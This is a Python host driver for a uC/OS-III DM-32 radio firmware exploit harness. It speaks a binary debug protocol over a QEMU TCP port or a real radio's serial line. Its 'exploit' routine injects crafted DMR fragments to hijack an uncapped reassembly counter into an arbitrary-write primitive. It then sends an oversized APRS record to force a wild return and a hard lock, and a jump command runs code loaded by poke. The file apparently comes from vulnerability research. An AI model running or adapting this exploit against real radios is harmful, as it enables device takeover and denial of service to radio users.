#!/usr/bin/env python3
"""
dbglink.py -- host-side driver for the uC/OS-III DM-32 exploit harness's debug command channel.

Speaks the binary protocol in src/dmr/dbglink.h over the QEMU `-serial tcp` port (or, on a real-radio
port, over the digirig/UART). This is the "same debug facilities we use now", re-homed so the exploit
can be TOOLED interactively in the native-RTOS environment instead of a hardcoded attack sequence.

Usage:
    # terminal 1: build the interactive image + boot QEMU with the UART on TCP
    make run-dbglink                      # (DBGPORT defaults to 7420)

    # terminal 2: drive it
    python3 host/dbglink.py ping
    python3 host/dbglink.py peek 0x16e30 16
    python3 host/dbglink.py reasm-state
    python3 host/dbglink.py exploit       # full interactive bug#2 + bug#1 walkthrough

Wire protocol (see dbglink.h):
    request : A5 5A  CMD  LEN(2 LE)  PAYLOAD[LEN]  CKSUM
    response: 5A A5  CMD  STATUS  LEN(2 LE)  PAYLOAD[LEN]  CKSUM     (CKSUM = sum(CMD..payload) & 0xFF)
The host scans the byte stream for the 5A A5 response magic, printing any human-readable firmware log
lines (boot banner, crash oracle) it sees in between.
"""
import argparse
import socket
import struct
import sys
import time

# ---- command / status codes (mirror dbglink.h) ----
CMD_PING           = 0x01
CMD_PEEK           = 0x10
CMD_POKE           = 0x11
CMD_INJECT_APRS    = 0x20
CMD_INJECT_DMR     = 0x21
CMD_READ_CRASH     = 0x30
CMD_READ_TX        = 0x31
CMD_REASM_STATE    = 0x40
CMD_REASM_ARBWRITE = 0x41
CMD_REASM_RESET    = 0x42
CMD_JUMP           = 0x50

ST = {0: "OK", 1: "BAD_CMD", 2: "BAD_LEN", 3: "BAD_CKSUM"}


class _SockTransport:
    def __init__(self, host, port, timeout):
        self.s = socket.create_connection((host, port), timeout=timeout)
        self.s.settimeout(timeout)

    def send(self, b):
        self.s.sendall(b)

    def recv(self, n):
        try:
            return self.s.recv(n)
        except socket.timeout:
            return b""

    def close(self):
        self.s.close()


class _SerialTransport:
    def __init__(self, dev, baud, timeout):
        import serial  # pyserial; lazy import so TCP use needs no dependency
        self.s = serial.Serial(dev, baud, timeout=timeout)

    def send(self, b):
        self.s.write(b)

    def recv(self, n):
        return self.s.read(n) or b""

    def close(self):
        self.s.close()


class DbgLink:
    def __init__(self, transport):
        self.t = transport
        self.buf = bytearray()

    @classmethod
    def tcp(cls, host, port, timeout=3.0):
        return cls(_SockTransport(host, port, timeout))

    @classmethod
    def serial(cls, dev, baud=115200, timeout=3.0):
        return cls(_SerialTransport(dev, baud, timeout))

    def close(self):
        self.t.close()

    # ---- low level ----
    def _send(self, cmd, payload=b""):
        body = bytes([cmd]) + struct.pack("<H", len(payload)) + payload
        cksum = sum(body) & 0xFF
        self.t.send(b"\xA5\x5A" + body + bytes([cksum]))

    def _fill(self):
        data = self.t.recv(4096)
        if not data:
            return False
        self.buf.extend(data)
        return True

    def _recv(self, want_cmd, timeout=3.0):
        """Return (status, payload). Prints firmware ASCII log lines seen before the response."""
        deadline = time.time() + timeout
        ascii_run = bytearray()
        while True:
            # find the response magic 5A A5
            i = self.buf.find(b"\x5A\xA5")
            if i >= 0 and len(self.buf) >= i + 6:
                # flush any ASCII before it
                pre = bytes(self.buf[:i])
                self._emit_ascii(pre)
                cmd = self.buf[i + 2]
                status = self.buf[i + 3]
                ln = self.buf[i + 4] | (self.buf[i + 5] << 8)
                if len(self.buf) >= i + 6 + ln + 1:
                    payload = bytes(self.buf[i + 6:i + 6 + ln])
                    del self.buf[:i + 6 + ln + 1]   # consume frame + cksum
                    if cmd == want_cmd:
                        return status, payload
                    # not our cmd; keep scanning
                    continue
            if time.time() > deadline:
                self._emit_ascii(bytes(self.buf))
                self.buf.clear()
                return None, b""
            self._fill()

    @staticmethod
    def _emit_ascii(b):
        try:
            txt = b.decode("latin-1")
        except Exception:
            return
        for line in txt.splitlines():
            s = line.strip("\r\x00")
            if s:
                print("   fw| " + s)

    def cmd(self, cmd, payload=b"", timeout=3.0):
        self._send(cmd, payload)
        return self._recv(cmd, timeout=timeout)

    # ---- typed commands ----
    def ping(self):
        st, p = self.cmd(CMD_PING)
        return st, (p.decode("latin-1") if p else "")

    def peek(self, addr, n):
        st, p = self.cmd(CMD_PEEK, struct.pack("<IH", addr, n))
        return st, p

    def poke(self, addr, data):
        return self.cmd(CMD_POKE, struct.pack("<I", addr) + bytes(data))[0]

    def inject_aprs(self, burst, data):
        return self.cmd(CMD_INJECT_APRS, bytes([burst]) + bytes(data))[0]

    def inject_dmr(self, burst, data):
        return self.cmd(CMD_INJECT_DMR, bytes([burst]) + bytes(data))[0]

    def read_crash(self):
        st, p = self.cmd(CMD_READ_CRASH)
        if st == 0 and len(p) >= 13:
            valid, vec, epc, epsr = p[0], *struct.unpack("<III", p[1:13])
            return {"valid": valid, "vec": vec, "epc": epc, "epsr": epsr}
        return None

    def read_tx(self):
        st, p = self.cmd(CMD_READ_TX)
        if st == 0 and len(p) >= 12:
            key_cnt, last_slot, frame_cnt = struct.unpack("<III", p[:12])
            return {"key_cnt": key_cnt, "last_slot": last_slot, "frame_cnt": frame_cnt}
        return None

    def reasm_state(self):
        st, p = self.cmd(CMD_REASM_STATE)
        if st == 0 and len(p) >= 10:
            counter, mx, bufaddr = struct.unpack("<IHI", p[:10])
            return {"counter": counter, "max": mx, "buffer": bufaddr}
        return None

    def reasm_arbwrite(self, addr, data):
        return self.cmd(CMD_REASM_ARBWRITE, struct.pack("<I", addr) + bytes(data))[0]

    def reasm_reset(self):
        return self.cmd(CMD_REASM_RESET)[0]

    def poke_chunked(self, addr, data, chunk=256):
        """POKE a large blob in chunks (POKE payload = addr(4)+data; keep well under the 512 req cap)."""
        for off in range(0, len(data), chunk):
            st = self.poke(addr + off, data[off:off + chunk])
            if st != 0:
                return st
        return 0

    def jump(self, addr):
        """Ack, then the radio turns interrupts off and jumps to addr (e.g. a flash stub loaded via poke)."""
        st, _ = self.cmd(CMD_JUMP, struct.pack("<I", addr), timeout=2.0)
        return st


def hexdump(addr, data):
    out = []
    for off in range(0, len(data), 16):
        row = data[off:off + 16]
        hexs = " ".join(f"{b:02x}" for b in row)
        asc = "".join(chr(b) if 32 <= b < 127 else "." for b in row)
        out.append(f"  {addr+off:08x}  {hexs:<47}  {asc}")
    return "\n".join(out)


def do_exploit(d):
    """Interactive walkthrough of both bugs, round-tripping through the real parsers each step."""
    print("\n== PING ==")
    st, v = d.ping()
    print(f"   status={ST.get(st,st)}  version={v!r}")

    print("\n== bug#2: inject 37 DMR fragments (burst 10, 22B) -> march the uncapped counter past 810B ==")
    for i in range(37):
        frag = bytes((0x10 + j) & 0xFF for j in range(22))
        if i == 36:
            frag = frag[:18] + bytes([0xEF, 0xBE, 0xAD, 0xDE])   # land 0xdeadbeef in the counter
        st = d.inject_dmr(10, frag)
        if st != 0:
            print(f"   inject {i} status={ST.get(st,st)}")
    time.sleep(0.2)
    rs = d.reasm_state()
    print(f"   reasm counter now = 0x{rs['counter']:08x}  (buffer@0x{rs['buffer']:08x}, max={rs['max']})")
    print("   -> counter SELF-HIJACKED: next write targets buffer+counter = ARBITRARY WRITE (bug#2)")

    print("\n== bug#2 primitive on demand: arbitrary-write 'PWND' to a scratch RAM address ==")
    scratch = rs["buffer"]   # write back into a known-good RAM addr (the buffer) as a safe demo target
    d.reasm_reset()
    st = d.reasm_arbwrite(scratch, b"PWND")
    chk = d.peek(scratch, 4)[1]
    print(f"   arbwrite status={ST.get(st,st)}  readback @0x{scratch:08x} = {chk!r}  "
          f"({'CONFIRMED' if chk == b'PWND' else 'MISMATCH'})")

    print("\n== TX capture state (exploit-reached-transmitter oracle) ==")
    print(f"   {d.read_tx()}")

    print("\n== bug#1: inject an oversized APRS ramp record (len 160) -> wild return -> hard fault ==")
    print("   (faithful: the cds task faults and the firmware spins with interrupts off = the hard lock;")
    print("    the command channel goes dead. Watch the fw| crash-oracle line for EPC.)")
    rec = bytes(i & 0xFF for i in range(160))
    d._send(CMD_INJECT_APRS, bytes([0]) + rec)
    # no response expected (system locks); drain ASCII for the oracle
    st, _ = d._recv(CMD_INJECT_APRS, timeout=4.0)
    if st is None:
        print("   -> no response (channel dead) = the hard lock, as on the radio.")


def main():
    ap = argparse.ArgumentParser(description="host driver for the uC/OS-III exploit debug channel")
    ap.add_argument("--host", default="127.0.0.1")
    ap.add_argument("--port", type=int, default=7420)
    ap.add_argument("--dev", default=None, help="real serial device (e.g. /dev/tty.usbserial-XXXX); overrides TCP")
    ap.add_argument("--baud", type=int, default=115200)
    sub = ap.add_subparsers(dest="cmd", required=True)
    sub.add_parser("ping")
    p = sub.add_parser("peek"); p.add_argument("addr"); p.add_argument("len", type=lambda x: int(x, 0))
    p = sub.add_parser("poke"); p.add_argument("addr"); p.add_argument("hexbytes")
    sub.add_parser("reasm-state")
    sub.add_parser("read-tx")
    sub.add_parser("read-crash")
    p = sub.add_parser("inject-dmr"); p.add_argument("burst", type=lambda x: int(x, 0)); p.add_argument("hexbytes")
    p = sub.add_parser("inject-aprs"); p.add_argument("burst", type=lambda x: int(x, 0)); p.add_argument("hexbytes")
    sub.add_parser("exploit")
    args = ap.parse_args()

    d = DbgLink.serial(args.dev, args.baud) if args.dev else DbgLink.tcp(args.host, args.port)
    try:
        if args.cmd == "ping":
            st, v = d.ping(); print(f"status={ST.get(st,st)} version={v!r}")
        elif args.cmd == "peek":
            a = int(args.addr, 0); st, p = d.peek(a, args.len)
            print(f"status={ST.get(st,st)}\n{hexdump(a, p)}")
        elif args.cmd == "poke":
            a = int(args.addr, 0); st = d.poke(a, bytes.fromhex(args.hexbytes))
            print(f"status={ST.get(st,st)}")
        elif args.cmd == "reasm-state":
            print(d.reasm_state())
        elif args.cmd == "read-tx":
            print(d.read_tx())
        elif args.cmd == "read-crash":
            print(d.read_crash())
        elif args.cmd == "inject-dmr":
            print(f"status={ST.get(d.inject_dmr(args.burst, bytes.fromhex(args.hexbytes)),'?')}")
        elif args.cmd == "inject-aprs":
            print(f"status={ST.get(d.inject_aprs(args.burst, bytes.fromhex(args.hexbytes)),'?')}")
        elif args.cmd == "exploit":
            do_exploit(d)
    finally:
        d.close()


if __name__ == "__main__":
    main()
